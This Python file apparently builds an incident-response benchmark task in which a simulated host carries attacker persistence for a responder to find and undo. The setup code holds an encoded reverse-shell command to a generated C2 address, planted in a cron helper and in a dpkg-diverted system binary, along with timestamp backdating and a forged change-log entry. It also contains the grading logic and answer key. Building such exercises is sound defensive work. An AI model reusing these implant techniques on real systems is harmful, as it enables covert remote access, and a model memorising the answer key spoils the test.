"""Remediation without an approval list: undo the part of each attacker change that goes beyond a legitimate one.

The evidence is the change log with its sign-offs, the package metadata of dpkg and the timeline of auth.log.
"""

import base64
import hashlib
import random
import re
from datetime import datetime, timedelta

from cmo.tasks import (
    ACCOUNT_PATHS, CHANGE_RULE, MOUNTED_FILES, UNEXPECTED_SHOWN, Scenario, Task, active_lines, internal_ip, public_ip, record_baseline,
    review_changes, shell, submit, sudo_rules, unchanged, with_indicators, write_file,
)
from cmo.tasks.intrusion import SUDOERS, ssh_key
from cmo.tasks.patch_service import APP_UID

MAX_STEPS = 50
ADMINS = ["alice", "bruno", "chen", "dana", "emeka", "farah"]
MECHANISMS = ("sudo", "cron", "key", "account", "package")
CHANGE_LOG = "/var/log/changes.log"
AUTH_LOG = "/var/log/auth.log"
YEAR = 2026
# The day of the package state in the image. The last change of the log must lie before the first run of the task.
IMAGE_DAY = datetime(YEAR, 11, 24)
FIRST_DAY = datetime(YEAR, 11, 26)
DPKG_LOG = "/var/log/dpkg.log"
# apt-get update creates these empty lock files, also when it fails without a network.
APT_LOCKS = ("/var/lib/apt/lists/lock", "/var/cache/apt/archives/lock")
LAST_START_DAYS = 13
SETUP_MARK = "/dev/shm/setup-start"
# The approved rule and the widened forms that an attacker writes instead. The first widened form is also the text of a
# rejected request in the change log.
SUDO_RULES = {
    "/etc/sudoers.d/deploy-app": (
        "Allow deploy to restart the app service without a password.",
        "deploy ALL=(root) NOPASSWD: /usr/bin/systemctl restart app",
        ["deploy ALL=(root) NOPASSWD: /usr/bin/systemctl *", "deploy ALL=(root) NOPASSWD: /usr/bin/systemctl restart *"],
    ),
    "/etc/sudoers.d/backup-rsync": (
        "Allow the backup pull of /srv/app over rsync.",
        "backup ALL=(root) NOPASSWD: /usr/bin/rsync --server --sender -logDtpre.iLsfxCIvu . /srv/app/",
        ["backup ALL=(root) NOPASSWD: /usr/bin/rsync *", "backup ALL=(root) NOPASSWD: /usr/bin/rsync --server --sender *"],
    ),
}
# An approved rule with a wildcard, so that "remove every wildcard" breaks a legitimate change.
SUPPORT_SUDOERS = "/etc/sudoers.d/support-logs"
SUPPORT_RULE = "%support ALL=(root) /usr/bin/journalctl -u app *"
CRON_JOBS = {
    "/etc/cron.d/report-rotate": (
        "Rotate the app reports every night.", "30 1 * * * app /usr/local/bin/rotate-reports --keep 14",
        "/usr/local/bin/rotate-reports", "#!/bin/sh\nfind /srv/app/reports -name '*.csv' -mtime +\"${2:-14}\" -delete\n",
    ),
    # Two commands in one approved job, so that "remove every extra command" breaks a legitimate change.
    "/etc/cron.d/db-dump": (
        "Dump the app database every night and keep a week of dumps.",
        "0 3 * * * backup /usr/local/bin/db-dump --out /var/backups/db && find /var/backups/db -mtime +7 -delete",
        "/usr/local/bin/db-dump", "#!/bin/sh\nmkdir -p \"$2\" && cp /srv/app/app.db \"$2/app-$(date +%F).db\"\n",
    ),
}
CRON_UIDS = {"app": APP_UID, "backup": "34", "root": "0"}  # backup is a system user of Debian
HELPERS = ["/usr/local/bin/report-sync", "/usr/local/sbin/cache-verify", "/usr/local/lib/app/index-warm"]
ROOT_KEYS = "/root/.ssh/authorized_keys"
DEPLOY_KEYS = "/home/deploy/.ssh/authorized_keys"
SERVICE = "metrics"
LOGIN_DEFS = "/etc/login.defs"
PACKAGED_BINARIES = ["/usr/bin/find", "/usr/bin/xargs", "/usr/bin/tail", "/usr/bin/du", "/usr/bin/cut"]
PACKAGED_SCRIPTS = ["/usr/bin/savelog", "/usr/bin/ldd", "/usr/sbin/e2scrub_all"]
HIDING_PLACES = ["/var/lib/dpkg", "/usr/share/misc", "/usr/lib"]
DIVERSIONS = "/var/lib/dpkg/diversions"
IMPLANT_LINE = "/dev/shm/implant-line"
# The item that a forged entry of the change log approves.
FORGED_SUDOERS = "/etc/sudoers.d/app-reports"
FORGED_RULE = "app ALL=(root) NOPASSWD: /usr/bin/find /srv/app/reports *"
READ_COMMANDS = ["/usr/bin/journalctl -u app --since today", "/usr/bin/tail -n 50 /var/log/syslog", "/usr/bin/systemctl status app"]
VPN_PREFIX = "10.8.0."
NOLOGIN = ("/usr/sbin/nologin", "/sbin/nologin")
LOCKED = ("!", "*")
FIRST_UID = 1100
ATTACK_DAY = 4
DAYS = 5
PAGE_LINES = 40
FILE_MARK = "==> file"
WORK_HOURS = (8, 17)
SESSION_MARGIN = timedelta(minutes=45)
# Seconds after the minute of a cron entry: the moment of its sudo line lies before SCRIPT_SAVED.
SCRIPT_SAVED = timedelta(seconds=9)
JOB_EDITED = timedelta(seconds=10)


def sudo_normal(line: str) -> str:
    return re.sub(r"\s*([,:=])\s*", r"\1", " ".join(line.split()))


def cron_normal(line: str) -> str:
    return " ".join(line.split())


def key_pairs(content: str | None) -> list:
    """The (type, base64 body) of each active key line, sorted. A line without a key counts as itself."""
    pairs = []
    for line in active_lines(content):
        parts = line.split()
        index = next((i for i, part in enumerate(parts[:-1]) if part.startswith(("ssh-", "ecdsa-"))), None)
        pairs.append(tuple(parts[index:index + 2]) if index is not None else (line,))
    return sorted(pairs)


def fingerprint(body: str) -> str:
    return "SHA256:" + base64.b64encode(hashlib.sha256(base64.b64decode(body)).digest()).decode().rstrip("=")


def table(content: str | None) -> dict[str, list[str]]:
    return {line.split(":")[0]: line.split(":") for line in active_lines(content)}


def password_hash(rng: random.Random) -> str:
    return f"$6${rng.randbytes(6).hex()}${base64.b64encode(rng.randbytes(64)).decode().replace('+', '.')[:86]}"


def decoder(rng: random.Random, command: str) -> str:
    """A shell snippet that prints `command`, in one of two encodings, so that one search does not find every implant."""
    if rng.random() < 0.5:
        return f"echo {base64.b64encode(command.encode()).decode()} | base64 -d"
    return "printf '%b' '" + "".join(f"\\x{byte:02x}" for byte in command.encode()) + "'"


def encoded_write(path: str, content: str) -> str:
    """A command that replaces the content of `path` and keeps its owner and mode."""
    return f"echo {base64.b64encode(content.encode()).decode()} | base64 -d > {path}"


def image_day_setup() -> str:
    """A shell snippet that moves the traces of the image build to the end of IMAGE_DAY, so that no package change
    looks later than the change log. Run it before setup writes anything else.

    The log lines of the build keep their order, and each file of the build gets the time of the last line of dpkg.log.
    """
    day, next_day = f"{IMAGE_DAY:%Y-%m-%d}", f"{IMAGE_DAY + timedelta(days=1):%Y-%m-%d}"
    prune = " -o ".join(f"-path {path}" for path in ("/proc", "/sys", "/dev", *MOUNTED_FILES))
    return (
        f"find /var/log -type f -newermt {next_day} ! -name '*.xz' ! -name '*.gz' -exec sed -i -E "
        f"'/{day}/!s/[0-9]{{4}}-[0-9]{{2}}-[0-9]{{2}}( +)[0-9]{{2}}:/{day}\\123:/g' {{}} +\n"
        f"built=\"$(tail -n 1 {DPKG_LOG} | cut -c 1-19)\"\n"
        f"find / -xdev \\( {prune} \\) -prune -o -newermt {next_day} -exec touch -h -d \"$built\" {{}} +\n"
    )


class Records(Task):
    name = "records"
    tier = "hard"
    max_steps = MAX_STEPS
    capabilities = ["CHOWN", "DAC_OVERRIDE", "FOWNER"]
    prompt = (
        "You are the incident responder on host srv01. Monitoring reports an interactive root shell after an SSH login "
        "that nobody on the team can explain. In the last days several admins changed this host, and the attacker made "
        "a few changes that look like theirs. There is no list of approved items. A change is legitimate only if "
        f"{CHANGE_LOG} has a dated entry for it with a Signed-off-by line; a rejected or pending entry approves nothing. "
        f"The attacker could write to the change log, but {AUTH_LOG} is intact: an entry counts only if {AUTH_LOG} shows "
        "its author running a sudo command on each file or the account that the entry names, in the minute of the entry. "
        "Find each change of the attacker and undo it, and keep every legitimate change as it is. If the attacker "
        "widened a legitimate item, restore it to exactly what its signed-off entry describes and do not remove it. "
        "Restore each file of an installed package that the attacker changed or replaced, and the package database in "
        "/var/lib/dpkg, to their packaged state. Do not add or delete an account, and lock no account "
        "beyond what its signed-off entry describes. "
        f"{CHANGE_RULE} You have {MAX_STEPS} steps. Then submit the account that the attacker logged in to, for example "
        "`alice`."
    )
    side_effects = (*SUDO_RULES, SUPPORT_SUDOERS, FORGED_SUDOERS, *CRON_JOBS, ROOT_KEYS, DEPLOY_KEYS, *ACCOUNT_PATHS,
                    CHANGE_LOG, DIVERSIONS, f"{DIVERSIONS}-old", *APT_LOCKS)
    # Seeds 0 to 3 cover each variant of the package change and of the forged entry.
    scoring_seeds = [0, 1, 2, 3]

    def generate(self, seed: int) -> Scenario:
        rng = random.Random(seed)
        # Each pair of seeds (2k, 2k + 1) covers all mechanisms: 3 attacker changes in the even seed, 2 in the odd one.
        order = list(MECHANISMS)
        random.Random(seed // 2).shuffle(order)
        attacked = set(order[:3] if seed % 2 == 0 else order[3:])
        admins = rng.sample(ADMINS, 3)
        victim = rng.choice(admins)
        scanner, home_ip = public_ip(rng), public_ip(rng)
        c2, port = public_ip(rng), rng.choice([443, 4444, 8443, 9001])
        command = f"bash -i >& /dev/tcp/{c2}/{port} 0>&1"
        payload = base64.b64encode(command.encode()).decode()
        hexed = "".join(f"\\x{byte:02x}" for byte in command.encode())
        # Each admin connects from two VPN addresses, and the attacker from a third one in the same range.
        hosts = iter(rng.sample(range(2, 250), 2 * len(admins) + 1))
        vpn = {admin: [f"{VPN_PREFIX}{next(hosts)}" for _ in range(2)] for admin in admins}
        attacker_ip = f"{VPN_PREFIX}{next(hosts)}"
        uids = {name: FIRST_UID + index for index, name in enumerate(["deploy", *admins])}
        service_uid = rng.randrange(990, 999)
        admin_keys = {admin: ssh_key(rng, f"{admin}@laptop-{rng.randrange(10, 99)}") for admin in admins}
        ci_key = ssh_key(rng, f"ci@build-{rng.randrange(10, 99)}")
        start = FIRST_DAY + timedelta(days=rng.randrange(LAST_START_DAYS))
        attack_start = start + timedelta(days=ATTACK_DAY, hours=rng.randrange(1, 4), minutes=rng.randrange(0, 50))

        targets = {
            "sudo": rng.choice(list(SUDO_RULES)), "cron": rng.choice(list(CRON_JOBS)),
            "key": rng.choice([ROOT_KEYS, DEPLOY_KEYS]),
        }

        def ticket_time(before_attack: bool) -> datetime:
            day = rng.randrange(ATTACK_DAY if before_attack else DAYS)
            return start + timedelta(days=day, hours=rng.randrange(*WORK_HOURS), minutes=rng.randrange(60))

        def hit(mechanism: str, path: str | None = None) -> bool:
            return mechanism in attacked and (path is None or targets.get(mechanism) == path)

        entries = []
        attack_end = attack_start + timedelta(minutes=20 + rng.randrange(10))
        # The sessions of one user never overlap, so that each sudo line belongs to exactly one session.
        busy = {admin: [] for admin in admins}
        busy[victim].append((attack_start, attack_end))

        def reserve(user: str, moment_of) -> datetime:
            while True:
                moment = moment_of()
                low, high = moment - SESSION_MARGIN, moment + SESSION_MARGIN
                if all(high < opened or low > closed for opened, closed in busy[user]):
                    busy[user].append((low, high))
                    return moment

        def entry(summary: str, fields: list[tuple[str, str]], status: tuple, before_attack: bool = False, **extra) -> dict:
            author = rng.choice(admins)
            item = {"time": reserve(author, lambda: ticket_time(before_attack)), "author": author, "summary": summary,
                    "fields": fields, "status": status} | extra
            if status[0] in ("signed", "rejected"):
                item["status"] = (status[0], rng.choice([admin for admin in admins if admin != author]), *status[1:])
            entries.append(item)
            return item

        approved = ("signed",)
        service_line = f"{SERVICE}:x:{service_uid}:{service_uid}::/var/lib/{SERVICE}:/usr/sbin/nologin"
        account_entry = entry("Create the service user for the metrics exporter.",
                              [("Account", f"{service_line}, password locked")], approved, hit("account"),
                              command=f"/usr/sbin/useradd --system --home-dir /var/lib/{SERVICE} --shell /usr/sbin/nologin {SERVICE}")
        sudo_entries = {
            path: entry(summary, [("File", path), ("Rule", rule)], approved, hit("sudo", path), path=path)
            for path, (summary, rule, _) in SUDO_RULES.items()
        }
        sudo_entries[SUPPORT_SUDOERS] = entry("Let the support group read the app journal as root, with their password.",
                                              [("File", SUPPORT_SUDOERS), ("Rule", SUPPORT_RULE)], approved, path=SUPPORT_SUDOERS)
        cron_entries = {
            path: entry(summary, [("File", path), ("Job", line),
                                  ("Script", f"{script_path} (sha256 {hashlib.sha256(script.encode()).hexdigest()})")],
                        approved, hit("cron", path), path=path, script=script_path)
            for path, (summary, line, script_path, script) in CRON_JOBS.items()
        }
        key_entries = {
            admin: entry(f"Add the SSH key of {admin} for root logins.",
                         [("File", ROOT_KEYS), ("Key", f"{print_} {line.split()[2]}")], approved, hit("key", ROOT_KEYS), path=ROOT_KEYS)
            for admin, (line, print_) in admin_keys.items()
        }
        ci_entry = entry("Add the CI deploy key for the deploy user.",
                         [("File", DEPLOY_KEYS), ("Key", f"{ci_key[1]} {ci_key[0].split()[2]}")], approved, hit("key", DEPLOY_KEYS),
                         path=DEPLOY_KEYS)
        defs_entry = entry("Passwords expire after 90 days (security baseline).",
                           [("File", LOGIN_DEFS), ("Setting", "PASS_MAX_DAYS 90")], approved, path=LOGIN_DEFS)
        for path, (_, _, widened) in SUDO_RULES.items():
            entry(f"Widen the rule in {path}, so that one rule covers the related commands.", [("Rule", widened[0])],
                  ("rejected", "too broad"))
        rotate_line = CRON_JOBS["/etc/cron.d/report-rotate"][1].replace(" app ", " root ")
        entry("Run the report rotation as root, because it cannot delete some old reports.", [("Job", rotate_line)], ("pending",))
        # The attacker's backdated entry, which looks signed off. Its author ran no sudo command on its item at its time:
        # if seed // 2 is even, the author has no session then, else a session with another command.
        if seed % 2 == 0:
            forged = entry("Let the app user remove old reports as root.", [("File", FORGED_SUDOERS), ("Rule", FORGED_RULE)],
                           approved, True, path=FORGED_SUDOERS, forged=True)
        else:
            owner = rng.choice(admins)
            forged_key = ssh_key(rng, f"{owner}@laptop-{rng.randrange(10, 99)}")
            forged = entry(f"Add the new laptop key of {owner} for root logins.",
                           [("File", ROOT_KEYS), ("Key", f"{forged_key[1]} {forged_key[0].split()[2]}")], approved, True,
                           path=ROOT_KEYS, forged=True)
        forged["session"] = seed // 2 % 2 == 1

        entries.sort(key=lambda item: item["time"])
        number = rng.randrange(3000, 7000)
        for item in entries:
            number += rng.randrange(1, 9)
            item["ticket"] = f"CHG-{number}"

        def seconds(moment: datetime) -> datetime:
            return moment + timedelta(seconds=rng.randrange(10, 59))

        # The attacker's changes, one or two minutes apart, inside the session of the stolen account.
        attack_times = iter(attack_start + timedelta(minutes=4 + 2 * index, seconds=rng.randrange(60)) for index in range(8))
        mtimes: dict[str, datetime] = {}
        # The time at which a legitimate change created each file. An edit in place keeps the time of the directory.
        created: dict[str, datetime] = {}
        truth = {"victim": victim, "attacked": sorted(attacked), "c2": c2, "indicators": [payload, hexed, c2]}
        clean: dict[str, str] = {}

        passwd, shadow = "", ""
        groups, gshadows = "", ""
        for name, uid in uids.items():
            passwd += f"{name}:x:{uid}:{uid}::/home/{name}:/bin/bash\n"
            shadow += f"{name}:{password_hash(rng)}:20100:0:99999:7:::\n"
            groups += f"{name}:x:{uid}:\n"
            gshadows += f"{name}:!::\n"
        support = rng.sample(admins, 2)
        groups += f"support:x:1200:{','.join(support)}\n{SERVICE}:x:{service_uid}:\n"
        gshadows += f"support:!::{','.join(support)}\n{SERVICE}:!::\n"
        service_passwd, service_password = service_line, "!"
        mtimes["/etc/passwd"] = mtimes["/etc/shadow"] = mtimes["/etc/group"] = seconds(account_entry["time"])
        if "account" in attacked:
            service_passwd = service_line.replace(":/usr/sbin/nologin", ":/bin/bash")
            service_password = password_hash(rng)
            mtimes["/etc/passwd"] = mtimes["/etc/shadow"] = next(attack_times)
        passwd += f"{service_passwd}\n"
        shadow += f"{SERVICE}:{service_password}:20100:0:99999:7:::\n"
        sudo_members = ",".join(admins)
        setup = (
            f"touch {SETUP_MARK}\n{image_day_setup()}"
            f"printf '%s' '{passwd}' >> /etc/passwd\nprintf '%s' '{shadow}' >> /etc/shadow\n"
            f"printf '%s' '{groups}' >> /etc/group\nprintf '%s' '{gshadows}' >> /etc/gshadow\n"
            f"sed -i 's/^sudo:x:27:$/sudo:x:27:{sudo_members}/' /etc/group\n"
            f"sed -i 's/^sudo:\\*::$/sudo:*::{sudo_members}/' /etc/gshadow\n"
            f"mkdir -p /var/lib/{SERVICE} && chown {service_uid}:{service_uid} /var/lib/{SERVICE}\n"
            + "".join(f"mkdir -p /home/{name} && chown {uid}:{uid} /home/{name}\n" for name, uid in uids.items())
            + f"sed -i 's/^PASS_MAX_DAYS\\t.*/PASS_MAX_DAYS\\t90/' {LOGIN_DEFS}\n"
            + write_file("/etc/sudoers", SUDOERS, mode="440")
        )
        mtimes[LOGIN_DEFS] = seconds(defs_entry["time"])
        # The account tools and sed -i replace the file, so these also change the time of /etc.
        created[LOGIN_DEFS], created["/etc/passwd"] = mtimes[LOGIN_DEFS], mtimes["/etc/passwd"]

        for path, item in sudo_entries.items():
            rule = dict(item["fields"])["Rule"]
            clean[path] = f"# {item['ticket']}: {item['summary']}\n{rule}\n"
            content, mtimes[path] = clean[path], seconds(item["time"])
            created[path] = mtimes[path]
            if hit("sudo", path):
                content = clean[path].replace(rule, rng.choice(SUDO_RULES[path][2]))
                # The attacker may set the time of the file back to the time of its ticket.
                mtimes[path] = mtimes[path] if rng.random() < 0.5 else next(attack_times)
            setup += write_file(path, content, mode="440")

        for path, item in cron_entries.items():
            line, script_path, script = CRON_JOBS[path][1:]
            clean[path] = f"# {item['ticket']}: {item['summary']}\n{line}\n"
            content, mtimes[path] = clean[path], seconds(item["time"])
            created[path] = mtimes[path]
            setup += write_file(script_path, script, mode="755")
            # The author writes the script first, in the minute of the entry (see the sudo lines of auth.log).
            mtimes[script_path] = created[script_path] = item["time"] + SCRIPT_SAVED
            if hit("cron", path):
                helper = rng.choice(HELPERS)
                fields = line.split(" ", 6)
                truth["cron_user_changed"] = rng.random() < 0.5
                if truth["cron_user_changed"]:
                    fields[5] = "root"
                content = clean[path].replace(line, " ".join(fields) + f" && {helper}")
                mtimes[path] = mtimes[path] if rng.random() < 0.5 else next(attack_times)
                mtimes[helper] = mtimes[path]
                created[helper] = attack_start + timedelta(minutes=3)
                setup += write_file(helper, f"#!/bin/bash\nbash -c \"$({decoder(rng, command)})\" >/dev/null 2>&1 &\n", mode="755")
                truth["helper"] = helper
            setup += write_file(path, content)
        if forged["path"] == FORGED_SUDOERS:
            setup += write_file(FORGED_SUDOERS, f"# {forged['ticket']}: {forged['summary']}\n{FORGED_RULE}\n", mode="440")
            # The attacker sets the time of the file to the time of the forged entry.
            mtimes[FORGED_SUDOERS] = created[FORGED_SUDOERS] = seconds(forged["time"])

        attacker_key, _ = ssh_key(rng, "")
        root_lines = [line for line, _ in admin_keys.values()]
        deploy_lines = [ci_key[0]]
        truth["root_keys"], truth["deploy_keys"] = list(root_lines), list(deploy_lines)
        mtimes[ROOT_KEYS] = seconds(max(item["time"] for item in key_entries.values()))
        created[ROOT_KEYS] = min(item["time"] for item in key_entries.values())
        mtimes[DEPLOY_KEYS] = created[DEPLOY_KEYS] = seconds(ci_entry["time"])
        if forged["path"] == ROOT_KEYS:
            root_lines.insert(rng.randrange(len(root_lines) + 1), forged_key[0])
            mtimes[ROOT_KEYS] = max(mtimes[ROOT_KEYS], seconds(forged["time"]))
            truth["forged_key"] = forged_key[0]
        if "key" in attacked:
            # The key copies the comment of a legitimate key in the same file, so only the fingerprint tells them apart.
            lines = root_lines if targets["key"] == ROOT_KEYS else deploy_lines
            copied = admin_keys[victim][0] if targets["key"] == ROOT_KEYS else ci_key[0]
            attacker_key = f"{attacker_key.split()[0]} {attacker_key.split()[1]} {copied.split()[2]}"
            lines.insert(rng.randrange(len(lines) + 1), attacker_key)
            mtimes[targets["key"]] = next(attack_times)
            truth["indicators"].append(attacker_key.split()[1])
        truth["attacker_key"] = attacker_key
        setup += write_file(ROOT_KEYS, "".join(f"{line}\n" for line in root_lines), mode="600")
        setup += write_file(DEPLOY_KEYS, "".join(f"{line}\n" for line in deploy_lines), owner="deploy", mode="600")

        if "package" in attacked:
            # A local diversion moves the packaged file away, so that dpkg --verify checks the moved original. Seeds 0 to 3
            # cover both variants: a wrapper in place of a packaged binary, or a packaged script with one more line.
            binary = seed // 2 % 2 == 0
            target = rng.choice(PACKAGED_BINARIES if binary else PACKAGED_SCRIPTS)
            hidden = f"{rng.choice(HIDING_PLACES)}/.{target.rsplit('/', 1)[1]}.{rng.randbytes(2).hex()}"
            setup += f"dpkg-divert --quiet --rename --divert {hidden} --add {target} 2>/dev/null\n"
            line = f"({decoder(rng, command)} | bash) >/dev/null 2>&1 &\n"
            if binary:
                setup += write_file(target, f"#!/bin/sh\n{line}exec {hidden} \"$@\"\n", mode="755")
            else:
                setup += (write_file(IMPLANT_LINE, line) + f"sed '{rng.randrange(1, 5)}r {IMPLANT_LINE}' {hidden} > {target}\n"
                          f"chmod 755 {target}\nrm {IMPLANT_LINE}\n")
            setup += f"touch -r {hidden} {target}\n"
            mtimes[DIVERSIONS] = mtimes[f"{DIVERSIONS}-old"] = next(attack_times)
            created[hidden] = attack_start + timedelta(minutes=3)
            truth["package"], truth["hidden"] = target, hidden

        # The auth.log timeline: a session of the author around each entry, noise, a scanner and the attacker.
        events: list[tuple[datetime, str]] = []
        genuine = [item for item in entries if item["status"][0] == "signed" and not item.get("forged")]
        home_entry = rng.choice([item for item in genuine if item["author"] != victim])
        password_entry = rng.choice([item for item in genuine if item["author"] != victim])
        root_shell_entry = rng.choice(genuine)

        def session(user: str, opened: datetime, closed: datetime, source: str, method: str, commands: list) -> None:
            pid = rng.randrange(1000, 60000)
            proof = "" if method == "password" else f": ED25519 {admin_keys[user][1]}"
            events.append((opened, f"sshd[{pid}]: Accepted {method} for {user} from {source} port {rng.randrange(30000, 65000)} ssh2{proof}"))
            events.append((opened, f"sshd[{pid}]: pam_unix(sshd:session): session opened for user {user}(uid={uids[user]}) by (uid=0)"))
            terminal = rng.randrange(0, 4)
            for moment, command in commands:
                events.append((moment, f"sudo:    {user} : TTY=pts/{terminal} ; PWD=/home/{user} ; USER=root ; COMMAND={command}"))
            events.append((closed, f"sshd[{pid}]: pam_unix(sshd:session): session closed for user {user}"))

        for item in entries:
            if item.get("forged") and not item["session"]:
                continue
            opened = item["time"] - timedelta(minutes=rng.randrange(3, 15), seconds=rng.randrange(60))
            closed = item["time"] + timedelta(minutes=rng.randrange(5, 40))
            moment = item["time"] + timedelta(seconds=rng.randrange(0, 9))
            commands = []
            if item.get("forged"):
                commands = [(moment, rng.choice(READ_COMMANDS))]
            elif item["status"][0] == "signed":
                if item.get("script"):
                    commands = [(moment, f"/usr/bin/vi {item['script']}"), (item["time"] + JOB_EDITED, f"/usr/bin/vi {item['path']}")]
                else:
                    commands = [(moment, item.get("command", f"/usr/bin/vi {item.get('path')}"))]
                if item is root_shell_entry:
                    commands.append((commands[-1][0] + timedelta(seconds=rng.randrange(30, 90)), "/bin/bash"))
            source = home_ip if item is home_entry else rng.choice(vpn[item["author"]])
            session(item["author"], opened, closed, source, "password" if item is password_entry else "publickey", commands)
        for _ in range(rng.randrange(10, 18)):
            admin = rng.choice(admins)
            hours = (0, 5) if rng.random() < 0.15 else WORK_HOURS
            opened = reserve(admin, lambda: start + timedelta(days=rng.randrange(DAYS), hours=rng.randrange(*hours),
                                                              minutes=rng.randrange(60), seconds=rng.randrange(60)))
            length = timedelta(minutes=rng.randrange(2, 30))
            reads = [(opened + length / 2, rng.choice(READ_COMMANDS))] if rng.random() < 0.4 else []
            session(admin, opened, opened + length, rng.choice(vpn[admin]), "publickey", reads)
        session(victim, attack_start, attack_end, attacker_ip, "password",
                [(attack_start + timedelta(minutes=1, seconds=rng.randrange(60)), "/bin/bash")])
        for day in range(DAYS):
            for path, item in cron_entries.items():
                minute, hour, *_, user = CRON_JOBS[path][1].split()[:6]
                moment = start + timedelta(days=day, hours=int(hour), minutes=int(minute))
                if moment < item["time"]:
                    continue
                if truth.get("cron_user_changed") and path == targets["cron"] and moment > attack_end:
                    user = "root"
                pid, uid = rng.randrange(1000, 60000), CRON_UIDS[user]
                events.append((moment, f"CRON[{pid}]: pam_unix(cron:session): session opened for user {user}(uid={uid}) by (uid=0)"))
                events.append((moment + timedelta(seconds=rng.randrange(1, 40)), f"CRON[{pid}]: pam_unix(cron:session): session closed for user {user}"))
        for _ in range(rng.randrange(150, 250)):
            user = rng.choice(["root", "admin", "test", "oracle", "ubuntu", *admins])
            events.append((start + timedelta(minutes=rng.uniform(0, DAYS * 1440)),
                           f"sshd[{rng.randrange(1000, 60000)}]: Failed password for {user} from {scanner} port {rng.randrange(30000, 65000)} ssh2"))
        events.sort(key=lambda event: event[0])
        auth_log = "".join(f"{moment:%b %d %H:%M:%S} srv01 {message}\n" for moment, message in events)
        setup += write_file(AUTH_LOG, auth_log, mode="640")
        mtimes[AUTH_LOG] = events[-1][0]

        change_log = "# Change log of srv01. Times are UTC. A change goes live only after a Signed-off-by line.\n"
        for item in entries:
            change_log += f"\n{item['time']:%Y-%m-%d %H:%M} UTC  {item['ticket']}  author: {item['author']}\n    {item['summary']}\n"
            change_log += "".join(f"    {name}: {value}\n" for name, value in item["fields"])
            status = item["status"]
            change_log += {"signed": lambda: f"    Signed-off-by: {status[1]}\n",
                           "rejected": lambda: f"    Rejected-by: {status[1]} ({status[2]})\n",
                           "pending": lambda: "    Status: waiting for sign-off\n"}[status[0]]()
        setup += write_file(CHANGE_LOG, change_log, mode="640")
        mtimes[CHANGE_LOG] = entries[-1]["time"] + timedelta(minutes=2)

        for path, moment in created.items():
            directory = path.rsplit("/", 1)[0]
            mtimes[directory] = max(mtimes.get(directory, moment), moment)
        # Every other path that the setup created or changed gets a time before the first change in the log.
        setup += (
            f"find / -xdev \\( -path /proc -o -path /sys -o -path /dev \\) -prune -o -newer {SETUP_MARK} -print0"
            f" | xargs -0 touch -h -d '{start - timedelta(hours=rng.randrange(12, 20)):%Y-%m-%d %H:%M:%S}'\nrm -f {SETUP_MARK}\n"
        )
        setup += "".join(f"touch -h -d '{moment:%Y-%m-%d %H:%M:%S}' {path}\n" for path, moment in mtimes.items())

        truth |= {
            "clean": clean, "targets": targets, "service_line": service_line, "forged": forged["path"],
            "sudo_rules": {path: dict(item["fields"])["Rule"] for path, item in sudo_entries.items()},
            "cron_jobs": {path: CRON_JOBS[path][1] for path in CRON_JOBS},
            "admins": admins, "decoy": home_entry["author"], "scripts": [CRON_JOBS[path][2] for path in CRON_JOBS],
        }
        return Scenario(truth=truth, setup=setup)

    def attack_paths(self, scenario):
        return [scenario.truth[name] for name in ("helper", "hidden") if scenario.truth.get(name)]

    def observe(self, sandbox, scenario):
        record_baseline(self, sandbox, scenario)
        files = [LOGIN_DEFS, "/etc/group", "/etc/gshadow", *scenario.truth["scripts"]]
        scenario.runtime["kept"] = {path: sandbox.read_file(path) for path in files}
        scenario.runtime["passwd"] = table(sandbox.read_file("/etc/passwd"))
        scenario.runtime["shadow"] = table(sandbox.read_file("/etc/shadow"))

    def checkpoints(self, sandbox, scenario, answer):
        named = {word for word in re.findall(r"[a-z][a-z0-9_-]*", (answer or "").lower()) if word in ADMINS}
        return {"finding": named == {scenario.truth["victim"]}}

    def health(self, sandbox, scenario):
        """Each item of the change log matches its signed-off entry exactly, so a left attacker change fails like a
        broken legitimate one. A partial clean-up then scores 0."""
        truth, runtime = scenario.truth, scenario.runtime
        checks = {}
        for path, rule in truth["sudo_rules"].items():
            checks[f"as signed off: {path}"] = [sudo_normal(line) for line in sudo_rules(sandbox.read_file(path))] == [sudo_normal(rule)]
        for path, line in truth["cron_jobs"].items():
            checks[f"as signed off: {path}"] = [cron_normal(job) for job in active_lines(sandbox.read_file(path))] == [cron_normal(line)]
        for path, lines in ((ROOT_KEYS, truth["root_keys"]), (DEPLOY_KEYS, truth["deploy_keys"])):
            checks[f"as signed off: {path}"] = key_pairs(sandbox.read_file(path)) == key_pairs("\n".join(lines))
        passwd_content, shadow_content = sandbox.read_file("/etc/passwd"), sandbox.read_file("/etc/shadow")
        passwd, shadow = table(passwd_content), table(shadow_content)
        expected = runtime["passwd"] | {SERVICE: truth["service_line"].split(":")}
        service = passwd.get(SERVICE, [])
        # A new password is fine, so a responder may reset the password of the stolen account. A change of the lock
        # state is not, except the lock that the entry of the service account asks for.
        shadow_kept = all(
            name in shadow and shadow[name][3:] == fields[3:]
            and shadow[name][1].startswith(LOCKED) == (name == SERVICE or fields[1].startswith(LOCKED))
            for name, fields in runtime["shadow"].items()
        )
        checks["as signed off: accounts"] = (
            len(active_lines(passwd_content)) == len(passwd) == len(expected)
            and len(active_lines(shadow_content)) == len(shadow) == len(runtime["shadow"])
            and all(passwd.get(name) == fields for name, fields in expected.items() if name != SERVICE)
            and service[:6] == expected[SERVICE][:6] and len(service) == 7 and service[6] in NOLOGIN and shadow_kept
        )
        checks["unchanged: login.defs, groups and cron scripts"] = all(
            sorted(active_lines(sandbox.read_file(path))) == sorted(active_lines(content)) if path.startswith("/etc/g")
            else sandbox.read_file(path) == content
            for path, content in runtime["kept"].items()
        )
        if truth.get("helper"):
            checks[f"removed: {truth['helper']}"] = not active_lines(sandbox.read_file(truth["helper"]))
        # A declared side effect in every seed, so a seed without the forged file must not get a rule there either.
        checks[f"no rule: {FORGED_SUDOERS}"] = not sudo_rules(sandbox.read_file(FORGED_SUDOERS))
        packaged = [DIVERSIONS, *([truth["package"]] if truth.get("package") else [])]
        current, image = sandbox.file_states(packaged), sandbox.file_states(packaged, image=True)
        for path in packaged:
            checks[f"as packaged: {path}"] = path in current and unchanged(current[path], image.get(path))
        if truth.get("hidden"):
            checks[f"removed: {truth['hidden']}"] = not sandbox.exists(truth["hidden"])
        return checks | self.change_health(sandbox, scenario)

    def change_health(self, sandbox, scenario) -> dict[str, bool]:
        """The changed-path checks, where a file that has the content, mode and owner of the image also counts as kept."""
        unexpected, touched = review_changes(self, sandbox, scenario)
        unexpected += [path for path in APT_LOCKS if touched.get(path, "") != ""]
        current, image = sandbox.file_states(unexpected), sandbox.file_states(unexpected, image=True)
